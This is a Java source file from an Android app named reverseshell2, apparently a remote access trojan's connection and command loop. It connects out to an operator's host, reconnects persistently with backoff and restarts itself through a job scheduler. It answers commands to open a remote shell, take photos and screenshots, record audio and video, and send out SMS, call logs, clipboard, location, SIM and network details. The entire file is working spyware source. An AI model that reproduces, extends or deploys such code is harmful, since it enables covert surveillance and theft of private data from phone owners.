package com.example.reverseshell2;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.os.AsyncTask;
import android.os.Build;
import android.util.Log;

import androidx.core.content.ContextCompat;

import com.example.reverseshell2.Payloads.CameraPreview;
import com.example.reverseshell2.Payloads.audioManager;
import com.example.reverseshell2.Payloads.ipAddr;
import com.example.reverseshell2.Payloads.locationManager;
import com.example.reverseshell2.Payloads.newShell;
import com.example.reverseshell2.Payloads.readCallLogs;
import com.example.reverseshell2.Payloads.readSMS;
import com.example.reverseshell2.Payloads.vibrate;
import com.example.reverseshell2.Payloads.videoRecorder;

import java.io.IOException;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.net.SocketTimeoutException;
import java.util.concurrent.atomic.AtomicBoolean;

/**
 * Single persistent connection loop.
 *
 * One AsyncTask owns the socket for its whole life: connect with timeout,
 * serve frames, and on any failure close the socket in finally and retry
 * with exponential backoff. No nested task spawning, no leaked sockets, no
 * duplicate sessions (the static guard makes extra instances no-ops).
 */
public class tcpConnection extends AsyncTask<String, Void, Void> {

    Activity activity;
    functions functions;
    Context context;

    newShell shell;
    ipAddr ipAddr = new ipAddr();
    private CameraPreview mPreview;

    static String TAG = "tcpConnectionClass";
    vibrate vibrate;
    readSMS readSMS;
    locationManager locationManager;
    audioManager audioManager;
    com.example.reverseshell2.Payloads.videoRecorder videoRecorder;
    com.example.reverseshell2.Payloads.readCallLogs readCallLogs;

    private static final AtomicBoolean SESSION_RUNNING = new AtomicBoolean(false);

    public tcpConnection(Activity activity, Context context) {
        this.activity = activity;
        this.context = context;
        functions = new functions(activity);
        mPreview = new CameraPreview(context);
        vibrate = new vibrate(context);
        readSMS = new readSMS(context);
        locationManager = new locationManager(context, activity);
        audioManager = new audioManager();
        videoRecorder = new videoRecorder();
        readCallLogs = new readCallLogs(context, activity);
        shell = new newShell(activity, context);
    }

    private void scheduleRestart() {
        Log.d(TAG, "scheduling persistence restart");
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            functions.jobScheduler(context);
        } else {
            context.startService(new Intent(context, mainService.class));
        }
    }

    @Override
    protected Void doInBackground(String... strings) {
        if (!SESSION_RUNNING.compareAndSet(false, true)) {
            Log.d(TAG, "session already running; not starting a duplicate");
            return null;
        }
        String host = strings.length > 0 ? strings[0] : config.IP;
        String port = strings.length > 1 ? strings[1] : config.port;
        long backoffMs = 3000;
        try {
            while (true) {
                Socket socket = null;
                try {
                    Log.d(TAG, "connecting to " + host + ":" + port);
                    socket = new Socket();
                    socket.connect(new InetSocketAddress(host, Integer.parseInt(port)), 5000);
                    socket.setTcpNoDelay(true);
                    proto.open(socket, Build.MODEL);
                    backoffMs = 3000;
                    serve(socket);
                } catch (SocketTimeoutException e) {
                    Log.d(TAG, "connect timed out");
                } catch (IOException e) {
                    Log.d(TAG, "connection error: " + e);
                } catch (Exception e) {
                    Log.d(TAG, "unexpected error: " + e);
                    e.printStackTrace();
                } finally {
                    proto.close();
                    shell.destroy();
                    if (socket != null) {
                        try {
                            socket.close();
                        } catch (IOException ignored) {
                        }
                    }
                }
                try {
                    Log.d(TAG, "retrying in " + backoffMs + "ms");
                    Thread.sleep(backoffMs);
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                    return null;
                }
                backoffMs = Math.min(backoffMs * 2, 30000);
            }
        } finally {
            SESSION_RUNNING.set(false);
        }
    }

    /** Command loop: read one framed command, answer, repeat. */
    private void serve(Socket socket) throws Exception {
        String raw;
        while ((raw = proto.recv()) != null) {
            if (shell.isActive()) {
                // while the shell runs, every frame is shell traffic
                shell.handleFrame(raw);
                continue;
            }
            String line = raw.trim();
            Log.d(TAG, line);
            if (line.equals("exit")) {
                Log.d(TAG, "operator closed the session");
                scheduleRestart();
                return;
            } else if (line.equals("camList")) {
                proto.send(functions.get_numberOfCameras());
            } else if (line.matches("takepic \\d+")) {
                functions.getScreenUp(activity);
                final String[] cameraid = line.split(" ");
                proto.sendAsync("IMAGE");
                try {
                    mPreview.startUp(Integer.parseInt(cameraid[1]));
                } catch (Exception e) {
                    e.printStackTrace();
                    proto.sendAsync("");  // empty payload: camera unavailable
                    new jumper(context).init();
                }
            } else if (line.equals("shell")) {
                proto.send("SHELL");
                shell.startShell();
            } else if (line.equals("getClipData")) {
                String clipboard_data = functions.readFromClipboard();
                if (clipboard_data != null) {
                    proto.send(clipboard_data);
                } else {
                    proto.send("No Clipboard Data Present");
                }
            } else if (line.equals("deviceInfo")) {
                proto.send(functions.deviceInfo());
            } else if (line.equals("help")) {
                proto.send("help");
            } else if (line.equals("clear")) {
                proto.send("Hello there, welcome to reverse shell of " + Build.MODEL);
            } else if (line.equals("getSimDetails")) {
                proto.send(functions.getPhoneNumber(context));
            } else if (line.equals("getIP")) {
                proto.send("Device Ip: " + ipAddr.getIPAddress(true));
            } else if (line.matches("vibrate \\d+")) {
                final String[] numbers = line.split(" ");
                vibrate.vib(Integer.parseInt(numbers[1]));
                proto.send("Vibrating " + numbers[1] + " time successful.");
            } else if (line.startsWith("getSMS ")) {
                String[] box = line.split(" ");
                if (box[1].equals("inbox") || box[1].equals("sent")) {
                    proto.sendAsync("readSMS " + box[1]);
                    proto.sendAsync(readSMS.readSMSBox(box[1]));
                } else {
                    proto.sendAsync("readSMS null");
                    proto.sendAsync("Wrong Command");
                }
            } else if (line.equals("getLocation")) {
                proto.sendAsync("getLocation");
                proto.sendAsync(locationManager.getLocation());
            } else if (line.equals("startAudio")) {
                Intent serviceIntent = new Intent(context, audioManager.class);
                serviceIntent.putExtra("ins", "startFore");
                ContextCompat.startForegroundService(context, serviceIntent);
            } else if (line.equals("stopAudio")) {
                Intent serviceIntent = new Intent(context, audioManager.class);
                serviceIntent.putExtra("ins", "stopFore");
                ContextCompat.startForegroundService(context, serviceIntent);
            } else if (line.matches("startVideo \\d+")) {
                final String[] cameraid = line.split(" ");
                Intent serviceIntent = new Intent(context, videoRecorder.class);
                serviceIntent.putExtra("ins", "startFore");
                serviceIntent.putExtra("cameraid", cameraid[1]);
                ContextCompat.startForegroundService(context, serviceIntent);
            } else if (line.equals("stopVideo")) {
                Intent serviceIntent = new Intent(context, videoRecorder.class);
                serviceIntent.putExtra("ins", "stopFore");
                ContextCompat.startForegroundService(context, serviceIntent);
            } else if (line.equals("getCallLogs")) {
                String call_logs = readCallLogs.readLogs();
                proto.sendAsync("callLogs");
                if (call_logs == null) {
                    proto.sendAsync("No call logs found on the device");
                } else {
                    proto.sendAsync(call_logs);
                }
            } else if (line.equals("getMACAddress")) {
                proto.send(ipAddr.getMACAddress(null));
            } else if (line.equals("screenshot")) {
                // marker first, payload follows from screenCapActivity
                proto.sendAsync("screenshot");
                Intent capIntent = new Intent(context, screenCapActivity.class);
                capIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                context.startActivity(capIntent);
            } else {
                proto.send("Unknown Command ");
            }
        }
        // recv() returned null: peer closed cleanly
        Log.d(TAG, "server closed the connection");
        scheduleRestart();
    }
}
